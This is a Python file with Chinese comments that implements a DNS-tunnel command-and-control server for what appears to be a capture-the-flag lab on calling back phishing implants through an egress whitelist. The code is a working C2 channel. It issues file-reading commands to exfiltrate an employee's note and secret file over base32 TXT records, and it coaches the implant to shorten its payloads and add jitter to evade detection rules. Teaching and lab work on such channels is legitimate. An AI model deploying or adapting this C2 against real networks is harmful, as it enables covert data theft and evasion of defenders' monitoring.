#!/usr/bin/env python3
"""C2 端：权威 DNS 服务端 + 命令控制端（纯标准库实现）。

场景对应题库 Q112——目标域设置出网白名单后，怎么让员工机上的钓鱼马子上线。
这里把 C2 信道完全搭在 DNS 上：员工机把上线、心跳、命令结果编码进 TXT 查询，
本程序解码查询、记录日志，并在 TXT 响应里下发命令与 flag。

为什么自己写 DNS 而不装 dnsmasq / iodine
-----------------------------------------
1. 教学要看得见：DNS 报文的每一字节都能在这份文件里找到，不用去翻工具文档。
2. 零依赖：只用 socket / struct / base32 / threading，任何有 Python 的机器能跑。
3. 禁用 tun 接口：iodine 靠 tun 转 IP 包，macOS Docker Desktop 内核实测转不了帧。
   这里只做"数据通道"这一层，用 TXT 查询/响应搬运字符串，正好够 C2 用。

DNS 协议（本项目自定义，极简）
-----------------------------
查询名：  <t><type>.<payload>.t.lab
  - <type> 一个字母：p=probe（L1 连通性）, c=checkin（L2 上线）,
                    g=get-command（取命令）, r=result（回传结果）,
                    z=reset（清状态机，重跑关卡用，绕过检测规则）
  - <payload> 是 base32（去掉 = 号，全大写，DNS 标签安全）
  - 固定后缀 t.lab，表示这是我们的权威域
响应：    TXT 记录，rdata = base32(回复文本)，按 255 字节分段

状态机（5 关）
-------------
  L1 probe  → 回 l1 flag（证明 DNS 通、TCP 不通）
  L2 checkin → 记上线，回 l2 flag + 第一条命令
  L3 result 含员工机 note 内容 → 回 l3 flag + 下一条命令
  L4 result 含敏感文件内容 → 回 l4 flag + 进入"检测模式"
  L5 检测模式下收到短 payload 且间隔够长（改马子+降频）→ 回 l5 flag

检测模式（对应题目"马子改造"那一问）
-------------------------------------
  真实防守会看 DNS 查询特征：payload 太长、心跳太规律。
  这里 stage>=3 后启用两条粗糙但真实的规则：
    ① result 的 payload 标签 > 20 字符 → 丢弃（不响应，模拟被识别）
    ② 两次查询间隔 < 2 秒 → 丢弃（模拟机器心跳被判定）
  马子要过关就得：缩短回传内容 + 加 sleep/jitter。
"""

import base64
import os
import re
import socket
import struct
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

DNS_PORT = 53
HTTP_PORT = 8080
LOG_PATH = "/var/log/c2/queries.log"
FLAG_DIR = "/flags"
DOMAIN_SUFFIX = ("t", "lab")

# 全局状态：单员工机场景，用一个字典够了。真实 C2 要按 session id 分会话。
state = {
    "stage": 0,          # 当前关卡进度
    "pending": "HELLO c2 ready",  # 下发给马子的命令
    "last_query": 0.0,   # 上次查询时间，用于检测模式的频率判定
}
state_lock = threading.Lock()


# ---------------------------------------------------------------------------
# DNS 报文解析工具：解析带指针压缩的域名，构造 TXT 响应
# ---------------------------------------------------------------------------

def parse_dns_name(data, offset):
    """解析 DNS 名称（含指针压缩），返回 (标签列表, 结束偏移)。"""
    labels = []
    jumped = False
    end = offset
    while True:
        length = data[offset]
        if length == 0:
            if not jumped:
                end = offset + 1
            break
        if length & 0xC0 == 0xC0:
            ptr = struct.unpack("!H", data[offset:offset + 2])[0] & 0x3FFF
            if not jumped:
                end = offset + 2
            jumped = True
            offset = ptr
            continue
        offset += 1
        labels.append(data[offset:offset + length].decode(errors="replace"))
        offset += length
    return labels, end


def b32decode_safe(s):
    """base32 解码：补回 = 号；非法输入返回 None。"""
    s = s.upper()
    try:
        return base64.b32decode(s + "=" * (-len(s) % 8)).decode(errors="replace")
    except Exception:
        return None


def build_txt_response(query, txid, question_end, text):
    """构造 DNS 响应：头 + 原问题 + 一条 TXT 记录（rdata 分段）。"""
    header = txid + struct.pack("!HHHHH", 0x8180, 1, 1, 0, 0)  # QR=1, RD/RA=1
    question = query[12:question_end]
    encoded = base64.b32encode(text.encode()).decode().upper().encode()
    txt = b"".join(
        bytes([len(encoded[i:i + 255])]) + encoded[i:i + 255]
        for i in range(0, len(encoded), 255)
    )
    answer_rr = b"\xc0\x0c" + struct.pack("!HHIH", 16, 1, 60, len(txt)) + txt
    return header + question + answer_rr


def read_flag(name):
    """读 flag 文件；文件不存在时给占位串，保证靶场即使缺文件也能跑。"""
    try:
        with open(os.path.join(FLAG_DIR, name), encoding="utf-8") as f:
            return f.read().strip()
    except OSError:
        return "flag{READ_ERROR_" + name + "}"


# ---------------------------------------------------------------------------
# 状态机：根据查询类型和内容推进关卡，返回要下发的文本
# ---------------------------------------------------------------------------

def handle_message(qtype, payload, qname_len):
    """返回 (回复文本, 是否丢弃)。丢弃=True 表示模拟检测命中、不响应。"""
    global_stage = state["stage"]

    with state_lock:
        now = time.time()
        # reset 必须在检测规则之前处理：否则 stage>=3 时连重置请求都会被
        # "快查询"规则丢掉，就永远清不了状态了。
        # 踩过这个坑：第一版把 reset 写在检测规则后面，通关后 reset 自己
        # 被 DROP fast query 拦掉，只能 docker restart c2 才能重来。
        if qtype == "z":
            state["stage"] = 0
            state["pending"] = "HELLO c2 ready"
            state["last_query"] = 0.0
            log("RESET state -> stage 0")
            return "RESET OK stage=0", False

        # 检测模式：stage>=3 后，长 payload 或高频查询直接丢弃。
        # 这是从防守视角反推的规则——马子必须"改"才能继续。
        if global_stage >= 3:
            if qtype == "r" and len(payload or "") > 20:
                log("DROP long payload (len=%d) stage=%d" % (len(payload or ""), global_stage))
                return None, True
            if now - state["last_query"] < 2.0:
                log("DROP fast query (gap=%.2fs) stage=%d" % (now - state["last_query"], global_stage))
                return None, True
        state["last_query"] = now

        if qtype == "p":
            # L1：连通性探测。只回 flag，不推进状态。
            return read_flag("l1.flag"), False

        if qtype == "c":
            # L2：上线。记录主机名，给 l2 flag，下发第一条命令。
            state["stage"] = max(state["stage"], 1)
            state["pending"] = "CAT /opt/employee/note.txt"
            return "CHECKIN OK " + read_flag("l2.flag"), False

        if qtype == "g":
            # 取命令：直接回当前 pending。
            return state["pending"], False

        if qtype == "r":
            text = payload or ""
            if global_stage < 2 and "EMPLOYEE_HOSTNAME" in text:
                # L3：员工机把本机 note 外带成功。
                state["stage"] = 2
                state["pending"] = "CAT /opt/employee/secret.txt"
                return "L3 PASS " + read_flag("l3.flag"), False
            if global_stage == 2 and "Q112DNS" in text:
                # L4：敏感文件内容外带成功（等价"看到飞书数据"）。
                state["stage"] = 3
                state["pending"] = "SLOWDOWN then send short result"
                return "L4 PASS " + read_flag("l4.flag"), False
            if global_stage >= 3 and text.strip().upper() in ("OK", "OKOK", "OK-OK"):
                # L5：马子缩短回传 + 降频，绕过检测模式。
                state["stage"] = 4
                state["pending"] = "DONE"
                return "L5 PASS " + read_flag("l5.flag"), False
            return "ACK", False

        return "ERR unknown type", False


def log(line):
    """追加写查询日志，给 check.sh 取证用。"""
    with open(LOG_PATH, "a", encoding="utf-8") as f:
        f.write(time.strftime("[%H:%M:%S] ") + line + "\n")


# ---------------------------------------------------------------------------
# DNS 服务主循环
# ---------------------------------------------------------------------------

def handle_query(data, addr, sock):
    """解析一个 DNS 查询，跑状态机，回 TXT 响应。"""
    if len(data) < 12:
        return
    txid = data[:2]
    qdcount = struct.unpack("!H", data[4:6])[0]
    if qdcount == 0:
        return
    labels, end = parse_dns_name(data, 12)
    qtype = struct.unpack("!H", data[end:end + 2])[0]
    if qtype != 16:  # 只处理 TXT
        return

    qname = ".".join(labels)
    log("QUERY from=%s name=%s" % (addr[0], qname))

    # 域名格式校验：<t><type>.<payload>.t.lab
    if len(labels) < 4 or labels[-2:] != list(DOMAIN_SUFFIX):
        sock.sendto(build_txt_response(data, txid, end + 4, "ERR bad domain"), addr)
        return
    tag = labels[0]
    if len(tag) < 2 or tag[0] != "t":
        sock.sendto(build_txt_response(data, txid, end + 4, "ERR bad tag"), addr)
        return
    qtype_letter = tag[1].lower()
    payload = None
    if len(labels[1]) > 1 or labels[1] != "x":
        payload = b32decode_safe(labels[1])

    reply, drop = handle_message(qtype_letter, payload, len(qname))
    if drop:
        # 静默丢弃是真实 IDS/C2 防护的常见行为：不回包，让探测方自己超时。
        return
    sock.sendto(build_txt_response(data, txid, end + 4, reply or "ERR"), addr)


def dns_loop():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind(("0.0.0.0", DNS_PORT))
    log("=== dns_c2 up on UDP %d ===" % DNS_PORT)
    print("[dns-c2] authoritative DNS on UDP :%d for *.t.lab" % DNS_PORT, flush=True)
    while True:
        data, addr = sock.recvfrom(65535)
        threading.Thread(target=handle_query, args=(data, addr, sock), daemon=True).start()


# ---------------------------------------------------------------------------
# 附带一个 HTTP 服务：专门给 L1 做"TCP 直连不通"的对照实验
# 员工机上 curl http://10.88.3.53:8080 应该超时（iptables DROP），
# 但 DNS 查询同一个 IP 的 53 端口能通。这就是白名单的单变量对照。
# ---------------------------------------------------------------------------

class ProbeHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        body = b"If you can read this, the egress whitelist FAILED.\n"
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass


def http_loop():
    ThreadingHTTPServer(("0.0.0.0", HTTP_PORT), ProbeHandler).serve_forever()


def main():
    os.makedirs(os.path.dirname(LOG_PATH), exist_ok=True)
    threading.Thread(target=http_loop, daemon=True).start()
    print("[dns-c2] direct HTTP probe on :%d (should be unreachable from employee)" % HTTP_PORT, flush=True)
    dns_loop()


if __name__ == "__main__":
    main()
